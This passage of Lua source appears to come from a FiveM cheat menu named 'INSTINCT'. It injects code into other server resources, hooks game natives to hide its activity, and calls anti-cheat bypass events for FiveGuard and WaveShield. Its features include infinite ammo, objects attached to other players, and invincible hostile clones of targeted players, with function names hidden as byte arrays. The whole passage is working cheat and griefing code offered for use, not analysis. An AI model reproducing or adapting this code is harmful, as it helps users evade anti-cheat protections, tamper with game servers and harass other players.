                    local x = math.rad(rot.x)
                    local num = math.abs(math.cos(x))
                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                end

                local function GetRightVector(rot)
                    local z = math.rad(rot.z)
                    return vector3(math.cos(z), math.sin(z), 0.0)
                end

                local function Clamp(val, min, max)
                    if val < min then return min end
                    if val > max then return max end
                    return val
                end

                _G.RotationToDirection = RotationToDirection
                _G.GetRightVector = GetRightVector
                _G.Clamp = Clamp

                hNative("RotationToDirection", function(originalFn, ...) return originalFn(...) end)
                hNative("GetRightVector", function(originalFn, ...) return originalFn(...) end)
                hNative("Clamp", function(originalFn, ...) return originalFn(...) end)
                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                hNative("IsVehicleSeatFree", function(originalFn, ...) return originalFn(...) end)
                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                hNative("CreateCam", function(originalFn, ...) return originalFn(...) end)
                hNative("DoesCamExist", function(originalFn, ...) return originalFn(...) end)
                hNative("SetCamCoord", function(originalFn, ...) return originalFn(...) end)
                hNative("SetCamRot", function(originalFn, ...) return originalFn(...) end)
                hNative("RenderScriptCams", function(originalFn, ...) return originalFn(...) end)
                hNative("DestroyCam", function(originalFn, ...) return originalFn(...) end)
                hNative("SetFocusEntity", function(originalFn, ...) return originalFn(...) end)
                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                hNative("IsControlPressed", function(originalFn, ...) return originalFn(...) end)
                hNative("GetDisabledControlNormal", function(originalFn, ...) return originalFn(...) end)
                hNative("TaskStandStill", function(originalFn, ...) return originalFn(...) end)
                hNative("SetFocusPosAndVel", function(originalFn, ...) return originalFn(...) end)
                hNative("StartExpensiveSynchronousShapeTestLosProbe", function(originalFn, ...) return originalFn(...) end)
                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                hNative("IsControlJustPressed", function(originalFn, ...) return originalFn(...) end)
                hNative("IsDisabledControlJustPressed", function(originalFn, ...) return originalFn(...) end)
                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                hNative("TaskWarpPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                hNative("SetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                hNative("GiveWeaponToPed", function(originalFn, ...) return originalFn(...) end)
                hNative("SetCurrentPedWeapon", function(originalFn, ...) return originalFn(...) end)
                hNative("ShootSingleBulletBetweenCoords", function(originalFn, ...) return originalFn(...) end)

                local rendering = SafeRunNative(GetRenderingCam)
                local camPos, camRot, camFov

                if rendering ~= -1 and rendering ~= nil then
                    camPos = SafeRunNative(GetCamCoord, rendering)
                    camRot = SafeRunNative(GetCamRot, rendering, 2)
                    camFov = SafeRunNative(GetCamFov, rendering)
                else
                    camPos = SafeRunNative(GetGameplayCamCoord)
                    camRot = SafeRunNative(GetGameplayCamRot, 2)
                    camFov = SafeRunNative(GetGameplayCamFov)
                end

                _G.INSTINCTFreecamObject = SafeRunNative(CreateCam, "DEFAULT_SCRIPTED_CAMERA", true)
                SafeRunNative(SetCamCoord, _G.INSTINCTFreecamObject, camPos.x, camPos.y, camPos.z)
                SafeRunNative(SetCamRot, _G.INSTINCTFreecamObject, camRot.x, camRot.y, camRot.z, 2)
                SafeRunNative(SetCamFov, _G.INSTINCTFreecamObject, camFov)
                SafeRunNative(RenderScriptCams, true, false, 0, true, true)

                local targetFov = 70.0
                local duration = 100
                local startFov = camFov
                local startTime = SafeRunNative(GetGameTimer)

                SafeRunNative(CreateThread, function()
                    while true do
                        local now = SafeRunNative(GetGameTimer)
                        local progress = (now - startTime) / duration

                        if progress >= 1.0 then
                            SafeRunNative(SetCamFov, _G.INSTINCTFreecamObject, targetFov)
                            break
                        end

                        local eased = 1 - (1 - progress) * (1 - progress)
                        SafeRunNative(SetCamFov, _G.INSTINCTFreecamObject, startFov + (targetFov - startFov) * eased)
                        SafeRunNative(Wait, 0)
                    end
                end)

                SafeRunNative(CreateThread, function()
                    while _G.INSTINCTFreecamThreadRunning do
                        SafeRunNative(Wait, 0)

                        if _G.INSTINCTFreecamObject then
                            local coords = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                            local rot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)
                            local beforeSpeed = _G.INSTINCTFreecamSpeed or 0.25
                            local speed = SafeRunNative(IsControlPressed, 0, 21) and beforeSpeed + 1.0 or beforeSpeed
                            local forward = _G.RotationToDirection(rot)
                            local right = _G.GetRightVector(rot)
                            local moveX, moveY, moveZ = 0, 0, 0

                            SafeRunNative(TaskStandStill, SafeRunNative(PlayerPedId), 10)
                            SafeRunNative(SetFocusPosAndVel, coords.x, coords.y, coords.z, 0.0, 0.0, 0.0)
                            
                            if SafeRunNative(IsControlPressed, 0, 32) then moveX = moveX + forward.x * speed moveY = moveY + forward.y * speed moveZ = moveZ + forward.z * speed end
                            if SafeRunNative(IsControlPressed, 0, 33) then moveX = moveX - forward.x * speed moveY = moveY - forward.y * speed moveZ = moveZ - forward.z * speed end
                            if SafeRunNative(IsControlPressed, 0, 34) then moveX = moveX - right.x * speed moveY = moveY - right.y * speed end
                            if SafeRunNative(IsControlPressed, 0, 35) then moveX = moveX + right.x * speed moveY = moveY + right.y * speed end
                            if SafeRunNative(IsControlPressed, 0, 22) then moveZ = moveZ + speed end
                            if SafeRunNative(IsControlPressed, 0, 36) then moveZ = moveZ - speed end

                            SafeRunNative(SetCamCoord, _G.INSTINCTFreecamObject, coords.x + moveX, coords.y + moveY, coords.z + moveZ)

                            local x = SafeRunNative(GetDisabledControlNormal, 0, 1)
                            local y = SafeRunNative(GetDisabledControlNormal, 0, 2)
                            local newPitch = _G.Clamp(rot.x - y * 5, -89.0, 89.0)
                            local newYaw = rot.z - x * 5
                            SafeRunNative(SetCamRot, _G.INSTINCTFreecamObject, newPitch, rot.y, newYaw, 2)
                        end
                    end
                end)
            else
                _G.INSTINCTFreecamEnabled = true
            end
        ]])
    else
        FreecamEnabled = false
        MachoSendDuiMessage(DUI, json.encode({ action = "displayFreecam", visible = false }))
        if GetResourceState("dre-scripts") == "started" then
            executeCode('dre-scripts', [[
                SafeRunNative(TriggerServerEvent, "dre-freecam:sv:deactivate")
            ]])
        elseif GetResourceState("xevi-freecam") == "started" then
            executeCode('xevi-freecam', [[
                SafeRunNative(TriggerServerEvent, "xevi-freecam:sv:setFreecamState", false)
                SafeRunNative(TriggerServerEvent, "xevi-freecam:sv:fiveguardbypassoff")
            ]])
        elseif GetResourceState("dre-freecam") == "started" then
            executeCode('dre-freecam', [[
                SafeRunNative(TriggerServerEvent, "catdev_freecam:sv:fiveguardbypassoff")
            ]])
        end
        executeCode(targetSafeRes, [[
            _G.INSTINCTFreecamEnabled = false
            _G.INSTINCTFreecamThreadRunning = false

            function hNative(nativeName, newFunction)
                local originalNative = _G[nativeName]
                if not originalNative or type(originalNative) ~= "function" then
                    return
                end

                _G[nativeName] = function(...)
                    return newFunction(originalNative, ...)
                end
            end

            hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
            hNative("Wait", function(originalFn, ...) return originalFn(...) end)
            hNative("IsVehicleSeatFree", function(originalFn, ...) return originalFn(...) end)
            hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
            hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
            hNative("CreateCam", function(originalFn, ...) return originalFn(...) end)
            hNative("SetCamCoord", function(originalFn, ...) return originalFn(...) end)
            hNative("SetCamRot", function(originalFn, ...) return originalFn(...) end)
            hNative("RenderScriptCams", function(originalFn, ...) return originalFn(...) end)
            hNative("DestroyCam", function(originalFn, ...) return originalFn(...) end)
            hNative("SetFocusEntity", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextFont", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextProportional", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextScale", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextDropShadow", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextEdge", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextOutline", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextCentre", function(originalFn, ...) return originalFn(...) end)
            hNative("SetTextColour", function(originalFn, ...) return originalFn(...) end)
            hNative("BeginTextCommandDisplayText", function(originalFn, ...) return originalFn(...) end)
            hNative("AddTextComponentSubstringPlayerName", function(originalFn, ...) return originalFn(...) end)
            hNative("EndTextCommandDisplayText", function(originalFn, ...) return originalFn(...) end)
            hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
            hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
            hNative("IsControlPressed", function(originalFn, ...) return originalFn(...) end)
            hNative("GetDisabledControlNormal", function(originalFn, ...) return originalFn(...) end)
            hNative("TaskStandStill", function(originalFn, ...) return originalFn(...) end)
            hNative("SetFocusPosAndVel", function(originalFn, ...) return originalFn(...) end)
            hNative("StartExpensiveSynchronousShapeTestLosProbe", function(originalFn, ...) return originalFn(...) end)
            hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
            hNative("IsControlJustPressed", function(originalFn, ...) return originalFn(...) end)
            hNative("IsDisabledControlJustPressed", function(originalFn, ...) return originalFn(...) end)
            hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
            hNative("TaskWarpPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
            hNative("SetEntityCoords", function(originalFn, ...) return originalFn(...) end)
            hNative("GiveWeaponToPed", function(originalFn, ...) return originalFn(...) end)
            hNative("SetCurrentPedWeapon", function(originalFn, ...) return originalFn(...) end)
            hNative("ShootSingleBulletBetweenCoords", function(originalFn, ...) return originalFn(...) end)

            SafeRunNative(RenderScriptCams, false, false, 0, true, true)
            if _G.INSTINCTFreecamObject then SafeRunNative(DestroyCam, _G.INSTINCTFreecamObject, false) _G.INSTINCTFreecamObject = nil end
            SafeRunNative(SetFocusEntity, PlayerPedId())
        ]])
    end
end

function INSTINCT:EnableInfiniteAmmo(checked)
    if checked then
        if not _G.InfiniteAmmo then
            _G.InfiniteAmmo = true
            CreateThread(function()
                while _G.InfiniteAmmo do
                    Wait(0)
                    local ped = PlayerPedId()
                    local _, weapon = GetCurrentPedWeapon(ped, true)
                    if weapon and weapon ~= 0 then
                        local w1, w2 = GetMaxAmmoInClip(ped, weapon, true)
                        local maxClip = type(w2) == "number" and w2 or (type(w1) == "number" and w1 or 999)
                        if maxClip > 0 then
                            SetAmmoInClip(ped, weapon, maxClip)
                        end
                        SetPedAmmo(ped, weapon, 999999)
                        if IsPedShooting(ped) then
                            local ammo = GetAmmoInPedWeapon(ped, weapon)
                            SetPedAmmo(ped, weapon, (type(ammo) == "number" and ammo or 999) + 1)
                        end
                    end
                end
            end)
        end
    else
        _G.InfiniteAmmo = false
    end
end

function INSTINCT:SpawnSelectedObject(playerIds)
    if not playerIds or #playerIds == 0 then
        self:Notify("error", "INSTINCT", "No players selected!", 3000)
        return
    end
    local model = self:GetSelectedObjectModel()
    if not model or #model == 0 then
        self:Notify("error", "INSTINCT", "Invalid object model!", 3000)
        return
    end
    local successCount = 0
    for _, playerId in ipairs(playerIds) do
        MachoInjectResource(targetSafeRes, string.format([[
            Citizen.CreateThread(function()
                local awidaowdhoa = {
                    ["GetHashKey"] = GetHashKey,
                    ["RequestModel"] = RequestModel,
                    ["GetGameTimer"] = GetGameTimer,
                    ["HasModelLoaded"] = HasModelLoaded,
                    ["Wait"] = Citizen.Wait,
                    ["GetActivePlayers"] = GetActivePlayers,
                    ["GetPlayerServerId"] = GetPlayerServerId,
                    ["GetPlayerPed"] = GetPlayerPed,
                    ["DoesEntityExist"] = DoesEntityExist,
                    ["GetEntityCoords"] = GetEntityCoords,
                    ["CreateObject"] = CreateObject,
                    ["SetEntityAsMissionEntity"] = SetEntityAsMissionEntity,
                    ["FreezeEntityPosition"] = FreezeEntityPosition,
                    ["AttachEntityToEntity"] = AttachEntityToEntity,
                    ["SetModelAsNoLongerNeeded"] = SetModelAsNoLongerNeeded
                }

                local sid = %d
                local modelName = "%s"
                local model = awidaowdhoa["GetHashKey"](modelName)

                awidaowdhoa["RequestModel"](model)
                local timeout = awidaowdhoa["GetGameTimer"]() + 5000
                while not awidaowdhoa["HasModelLoaded"](model) and awidaowdhoa["GetGameTimer"]() < timeout do
                    awidaowdhoa["Wait"](10)
                end
                
                if not awidaowdhoa["HasModelLoaded"](model) then return end

                local function getPedBySid(s)
                    for _, pid in ipairs(awidaowdhoa["GetActivePlayers"]()) do
                        if awidaowdhoa["GetPlayerServerId"](pid) == s then 
                            return awidaowdhoa["GetPlayerPed"](pid) 
                        end
                    end
                    return 0
                end

                local targetPed = getPedBySid(sid)
                if targetPed ~= 0 and awidaowdhoa["DoesEntityExist"](targetPed) then
                    local coords = awidaowdhoa["GetEntityCoords"](targetPed)
                    local obj = awidaowdhoa["CreateObject"](model, coords.x, coords.y, coords.z, true, true, false)
                    
                    if obj ~= 0 and awidaowdhoa["DoesEntityExist"](obj) then
                        awidaowdhoa["SetEntityAsMissionEntity"](obj, true, true)
                        awidaowdhoa["FreezeEntityPosition"](obj, true)
                        awidaowdhoa["AttachEntityToEntity"](obj, targetPed, 0, 0.0, 0.5, 0.0, 0.0, 0.0, 0.0, false, false, true, false, 0, true)
                    end
                end
                awidaowdhoa["SetModelAsNoLongerNeeded"](model)
            end)
        ]], playerId, model))
        successCount = successCount + 1
    end
end

function INSTINCT:SpawnSelectedObjects(playerIds)
    if not playerIds or #playerIds == 0 then
        self:Notify("error", "INSINTCT", "No players selected!", 3000)
        return
    end
    local model = self:GetSelectedObjectModel()
    if not model or #model == 0 then
        self:Notify("error", "INSTINCT", "Invalid object model!", 3000)
        return
    end
    local successCount = 0
    for _, playerId in ipairs(playerIds) do
        MachoInjectResource(targetSafeRes, string.format([[
            Citizen.CreateThread(function()
                local awidaowdhoa = {
                    ["GetHashKey"] = GetHashKey,
                    ["RequestModel"] = RequestModel,
                    ["GetGameTimer"] = GetGameTimer,
                    ["HasModelLoaded"] = HasModelLoaded,
                    ["Wait"] = Citizen.Wait,
                    ["GetActivePlayers"] = GetActivePlayers,
                    ["GetPlayerServerId"] = GetPlayerServerId,
                    ["GetPlayerPed"] = GetPlayerPed,
                    ["DoesEntityExist"] = DoesEntityExist,
                    ["GetEntityCoords"] = GetEntityCoords,
                    ["CreateObject"] = CreateObject,
                    ["SetEntityAsMissionEntity"] = SetEntityAsMissionEntity,
                    ["FreezeEntityPosition"] = FreezeEntityPosition,
                    ["AttachEntityToEntity"] = AttachEntityToEntity,
                    ["SetModelAsNoLongerNeeded"] = SetModelAsNoLongerNeeded
                }

                local sid = %d
                local modelName = "%s"
                local model = awidaowdhoa["GetHashKey"](modelName)

                awidaowdhoa["RequestModel"](model)
                local timeout = awidaowdhoa["GetGameTimer"]() + 5000
                while not awidaowdhoa["HasModelLoaded"](model) and awidaowdhoa["GetGameTimer"]() < timeout do
                    awidaowdhoa["Wait"](10)
                end
                
                if not awidaowdhoa["HasModelLoaded"](model) then return end

                local function getPedBySid(s)
                    for _, pid in ipairs(awidaowdhoa["GetActivePlayers"]()) do
                        if awidaowdhoa["GetPlayerServerId"](pid) == s then 
                            return awidaowdhoa["GetPlayerPed"](pid) 
                        end
                    end
                    return 0
                end

                local targetPed = getPedBySid(sid)
                if targetPed ~= 0 and awidaowdhoa["DoesEntityExist"](targetPed) then
                    local coords = awidaowdhoa["GetEntityCoords"](targetPed)
                    local obj = awidaowdhoa["CreateObject"](model, coords.x, coords.y, coords.z, true, true, false)
                    
                    if obj ~= 0 and awidaowdhoa["DoesEntityExist"](obj) then
                        awidaowdhoa["SetEntityAsMissionEntity"](obj, true, true)
                        awidaowdhoa["FreezeEntityPosition"](obj, true)
                    end
                end
                awidaowdhoa["SetModelAsNoLongerNeeded"](model)
            end)
        ]], playerId, model))
        successCount = successCount + 1
    end
end

local isSpectatorListVisible = false
Citizen.CreateThread(function()
    while true do
        Citizen.Wait(1000)

        if isSpectatorListVisible then
            local playerCoords = GetEntityCoords(PlayerPedId())
            local updatedSpecs = {}

            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                local ped = GetPlayerPed(playerId)

                if DoesEntityExist(ped) and playerId ~= PlayerId() then
                    local isVisible = IsEntityVisible(ped)
                    local dist = #(playerCoords - GetEntityCoords(ped))

                    if not isVisible and dist < 500.0 then
                        table.insert(updatedSpecs, {
                            id = GetPlayerServerId(playerId),
                            name = GetPlayerName(playerId),
                            distance = string.format("%.0fm", dist)
                        })
                    end
                end
            end

            INSTINCT:SendMessage({
                action = "displaySpectators",
                visible = true,
                spectators = updatedSpecs
            })
        end
    end
end)

local targetResource = nil
if GetResourceState("es_extended") == "started" and GetResourceState("timeless-emotes") == "started" then
    targetResource = "es_extended"
elseif GetResourceState("core") == "started" and GetResourceState("timeless-emotes") == "started" then
    targetResource = "core"
end

function INSTINCT:EnableInvisibility()
    local function HookNative(nativeName, newFunction)
        local originalNative = _G[nativeName]
        if not originalNative or type(originalNative) ~= "function" then
            return
        end
        _G[nativeName] = function(...)
            return newFunction(originalNative, ...)
        end
    end

    HookNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
    HookNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
    HookNative("IsEntityVisible", function(originalFn, ...) return true end)
    HookNative("IsEntityVisibleToScript", function(originalFn, ...) return true end)
    HookNative("SetEntityVisible", function(originalFn, ped, toggle, unk)
        if _G.INSTINCTInvisibility and _G.INSTINCTInvisibility.enabled then
            return originalFn(ped, false, unk)
        end
        return originalFn(ped, toggle, unk)
    end)

    if not _G.INSTINCTInvisibility then
        _G.INSTINCTInvisibility = {
            enabled = false,
            wasVisible = true,
        }
    end
    if not _G.INSTINCTInvisibility.enabled then
        _G.INSTINCTInvisibility.enabled = true
        local ped = PlayerPedId()
        _G.INSTINCTInvisibility.wasVisible = IsEntityVisible(ped)
        SetEntityVisible(ped, false, false)
        CreateThread(function()
            while _G.INSTINCTInvisibility and _G.INSTINCTInvisibility.enabled do
                local currentPed = PlayerPedId()
                if currentPed and DoesEntityExist(currentPed) then
                    SetEntityVisible(currentPed, false, false)
                end
                Wait(500)
            end
        end)
    end
end

function INSTINCT:DisableInvisibility()
    if _G.INSTINCTInvisibility and _G.INSTINCTInvisibility.enabled then
        _G.INSTINCTInvisibility.enabled = false
        local ped = PlayerPedId()
        if ped and DoesEntityExist(ped) then
            SetEntityVisible(ped, _G.INSTINCTInvisibility.wasVisible, false)
        end
    end
end

function INSTINCT:HandleAttackClonePlayer(playerIds)
    if not playerIds or #playerIds == 0 then return end

    local playerIdsStr = table.concat(playerIds, ",")
    MachoHookNative(0x240A18690AE96513, function(modelHash)
        return true, modelHash
    end)

    MachoHookNative(0xD49F9B0955C367DE, function(model, x, y, z, heading, isNetwork, thisScriptCheck)
        return true, model, x, y, z, heading, isNetwork, thisScriptCheck
    end)

    MachoInjectResourceRaw(targetSafeRes, string.format([[
        local function decode(tbl)
            local s = ""
            for i = 1, #tbl do s = s .. string.char(tbl[i]) end
            return s
        end
        local function g(n)
            return _G[decode(n)]
        end
        local function wait(n)
            return Citizen.Wait(n)
        end
        local function findClientIdByServerId(sid)
            local players = g({71,101,116,65,99,116,105,118,101,80,108,97,121,101,114,115})()
            for _, pid in ipairs(players) do
                if g({71,101,116,80,108,97,121,101,114,83,101,114,118,101,114,73,100})(pid) == sid then
                    return pid
                end
            end
            return nil
        end
        local function copyPedAppearance(sourcePed, targetPed)
            for i = 0, 11 do
                local drawable = g({71,101,116,80,101,100,68,114,97,119,97,98,108,101,86,97,114,105,97,116,105,111,110})(sourcePed, i)
                local texture = g({71,101,116,80,101,100,84,101,120,116,117,114,101,86,97,114,105,97,116,105,111,110})(sourcePed, i)
                g({83,101,116,80,101,100,67,111,109,112,111,110,101,110,116,86,97,114,105,97,116,105,111,110})(targetPed, i, drawable, texture, 2)
            end
            for i = 0, 7 do
                local propIndex = g({71,101,116,80,101,100,80,114,111,112,73,110,100,101,120})(sourcePed, i)
                local propTexture = g({71,101,116,80,101,100,80,114,111,112,84,101,120,116,117,114,101,73,110,100,101,120})(sourcePed, i)
                if propIndex ~= -1 then
                    g({83,101,116,80,101,100,80,114,111,112})(targetPed, i, propIndex, propTexture)
                else
                    g({67,108,101,97,114,80,101,100,80,114,111,112})(targetPed, i)
                end
            end
            local headBlendData = {g({71,101,116,80,101,100,72,101,97,100,66,108,101,110,100,68,97,116,97})(sourcePed)}
            if headBlendData[1] then
                g({83,101,116,80,101,100,72,101,97,100,66,108,101,110,100,68,97,116,97})(
                    targetPed,
                    headBlendData[2], -- shapeFirst
                    headBlendData[3], -- shapeSecond
                    headBlendData[4], -- shapeThird
                    headBlendData[5], -- skinFirst
                    headBlendData[6], -- skinSecond
                    headBlendData[7], -- skinThird
                    headBlendData[8], -- shapeMix
                    headBlendData[9], -- skinMix
                    headBlendData[10] -- thirdMix
                )
            end
        end
        local function clonePed(ped)
            local coords = g({71,101,116,69,110,116,105,116,121,67,111,111,114,100,115})(ped)
            local heading = g({71,101,116,69,110,116,105,116,121,72,101,97,100,105,110,103})(ped)
            local modelHash = g({71,101,116,69,110,116,105,116,121,77,111,100,101,108})(ped)
            g({82,101,113,117,101,115,116,77,111,100,101,108})(modelHash)
            local timeout = 0
            while not g({72,97,115,77,111,100,101,108,76,111,97,100,101,100})(modelHash) and timeout < 500 do
                wait(10)
                timeout = timeout + 1
            end
            if not g({72,97,115,77,111,100,101,108,76,111,97,100,101,100})(modelHash) then return end
            -- Spawn ped 2 units away from player
            local spawnRadius = 2.0
            local spawnX = coords.x + (math.random() * 2 - 1) * spawnRadius
            local spawnY = coords.y + (math.random() * 2 - 1) * spawnRadius
            local spawnZ = coords.z
            local clone = g({67,114,101,97,116,101,80,101,100})(4, modelHash, spawnX, spawnY, spawnZ, heading, true, true)
            if clone and g({68,111,101,115,69,110,116,105,116,121,69,120,105,115,116})(clone) then
                copyPedAppearance(ped, clone)
                g({83,101,116,69,110,116,105,116,121,65,115,77,105,115,115,105,111,110,69,110,116,105,116,121})(clone, true, true)
                g({83,101,116,77,111,100,101,108,65,115,78,111,76,111,110,103,101,114,78,101,101,100,101,100})(modelHash)
                local cloneGroup = g({65,100,100,82,101,108,97,116,105,111,110,115,104,105,112,71,114,111,117,112})("HOSTILE_CLONE_" .. tostring(clone))
                g({83,101,116,80,101,100,82,101,108,97,116,105,111,110,115,104,105,112,71,114,111,117,112,72,97,115,104})(clone, cloneGroup)
                g({83,101,116,82,101,108,97,116,105,111,110,115,104,105,112,66,101,116,119,101,101,110,71,114,111,117,112,115})(5, cloneGroup, g({71,101,116,72,97,115,104,75,101,121})("PLAYER"))
                g({83,101,116,82,101,108,97,116,105,111,110,115,104,105,112,66,101,116,119,101,101,110,71,114,111,117,112,115})(5, g({71,101,116,72,97,115,104,75,101,121})("PLAYER"), cloneGroup)
                
                local weaponHash = g({71,101,116,72,97,115,104,75,101,121})(decode({87,69,65,80,79,78,95,83,84,85,78,71,85,78}))
                g({71,105,118,101,87,101,97,112,111,110,84,111,80,101,100})(clone, weaponHash, 1000, false, true)
                local weaponEntity = g({71,101,116,67,117,114,114,101,110,116,80,101,100,87,101,97,112,111,110,69,110,116,105,116,121,73,110,100,101,120})(clone)
                if weaponEntity and g({68,111,101,115,69,110,116,105,116,121,69,120,105,115,116})(weaponEntity) then
                    g({83,101,116,69,110,116,105,116,121,65,115,77,105,115,115,105,111,110,69,110,116,105,116,121})(weaponEntity, true, true)
                end
                g({83,101,116,80,101,100,68,114,111,112,115,87,101,97,112,111,110,115,87,104,101,110,68,101,97,100})(clone, false)
                g({83,101,116,80,101,100,67,97,110,83,119,105,116,99,104,87,101,97,112,111,110})(clone, false)
                g({84,97,115,107,67,111,109,98,97,116,80,101,100})(clone, ped, 0, 16)
                g({83,101,116,80,101,100,67,111,109,98,97,116,65,116,116,114,105,98,117,116,101,115})(clone, 0, true) -- Always aggressive
                g({83,101,116,80,101,100,70,108,101,101,65,116,116,114,105,98,117,116,101,115})(clone, 0, false) -- Prevent fleeing
                g({83,101,116,69,110,116,105,116,121,73,110,118,105,110,99,105,98,108,101})(clone, true)
                g({83,101,116,80,101,100,67,97,110,82,97,103,100,111,108,108})(clone, false)
            end
        end
        local playerIds = {%s}
        for _, targetServerId in ipairs(playerIds) do
            local clientId = findClientIdByServerId(targetServerId)
            local ped = clientId and g({71,101,116,80,108,97,121,101,114,80,101,100})(clientId) or nil
            if ped and g({68,111,101,115,69,110,116,105,116,121,69,120,105,115,116})(ped) then
                clonePed(ped)
            end
        end
    ]], playerIdsStr))
end

function INSTINCT:SpawnSelectedVehicle(model)
    if not model or model == "" then return end
    local handled = false

    if not handled and GetResourceState("17mov_BuilderJob") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_BuilderJob', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("17mov_WindowCleaning") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_WindowCleaning', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("17mov_GarbageCollector") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_GarbageCollector', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("17mov_Deliverer") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_Deliverer', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("17mov_Electrician") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_Electrician', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("17mov_Postman") == "started" then
        handled = true
        MachoInjectResource2(3, '17mov_Postman', string.format([[
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            local spawnCoords = vector4(coords.x, coords.y, coords.z, heading)

            SpawnVehicle('%s', spawnCoords, true)
        ]], model))
    elseif not handled and GetResourceState("rryban_secure") == "started" then
        handled = true
        MachoInjectResourceRaw('lb-phone', string.format([[
            local vehicleData = {
                vehicle = json.encode({
                    model = %q,
                })
            }
            local ped = PlayerPedId()
            local coords = GetEntityCoords(ped)

            CreateFrameworkVehicle(vehicleData, coords)
        ]], model))
    elseif not handled and GetResourceState("jg-advancedgarages") == "started" then
        handled = true

        MachoInjectResourceRaw("jg-advancedgarages", string.format([[
            local coords = GetEntityCoords(PlayerPedId())
            spawnVehicleClient(1, %q, 'Instinct', coords, false, {}, false)
        ]], model))
    elseif not handled and GetResourceState("es_extended") == "started" then
        handled = true
        local coords = GetEntityCoords(PlayerPedId())
        local heading = GetEntityHeading(PlayerPedId())
        MachoInjectResourceRaw("es_extended", string.format([[
            local model = "%s"
            local coords = vector3(%f, %f, %f)
            local heading = %f
        
            if ESX and ESX.Game and ESX.Game.SpawnVehicle then
                ESX.Game.SpawnVehicle(model, coords, heading, function(vehicle)
                    if DoesEntityExist(vehicle) then
                        SetPedIntoVehicle(PlayerPedId(), vehicle, -1)
                    end
                end)
            end
        ]], model, coords.x, coords.y, coords.z, heading))
    end
end

function INSTINCT:SpawnSelectedWeapon(weaponModel)
    if not weaponModel or weaponModel == "" then return end

    local function encodeToByteArrayLiteral(str)
        local t = {}
        for i = 1, #str do t[i] = string.byte(str, i) end
        return table.concat(t, ",")
    end

    local weaponBytes = encodeToByteArrayLiteral(weaponModel)
    local playerPed = PlayerPedId()
    if not playerPed or playerPed <= 0 then return end

    local weaponHash = GetHashKey(weaponModel)
    if weaponHash == 0 then return end

    local WaveShit = GetResourceState("WaveShield") == 'started'

    if WaveShit then
        self:Notify("success", "INSTINCT", "Spawned Weapon via WaveShield Bypass V2", 3000)
    Injection(GetResourceState("ox_lib") == "started" and "ox_lib" or GetResourceState("WaveShield") == "started" and "WaveShield" or "any", string.format([[
            if not _G.INSTINCTWeaponBypass then
                _G.INSTINCTWeaponBypass = { enabled = false }
            end
            _G.INSTINCTWeaponBypass.enabled = true

            local function hNative(nativeName, newFunction)
                local originalNative = _G[nativeName]
                if not originalNative or type(originalNative) ~= "function" then return end
                _G[nativeName] = function(...) return newFunction(originalNative, ...) end
            end

            hNative("GetHashKey", function(orig, str) return orig(str) end)
            hNative("GiveWeaponToPed", function(orig, ped, hash, ammo, isHidden, equipNow)
                if _G.INSTINCTWeaponBypass and _G.INSTINCTWeaponBypass.enabled then
                    return orig(ped, hash, ammo, false, true)
                else
                    return orig(ped, hash, ammo, isHidden, equipNow)
                end
            end)
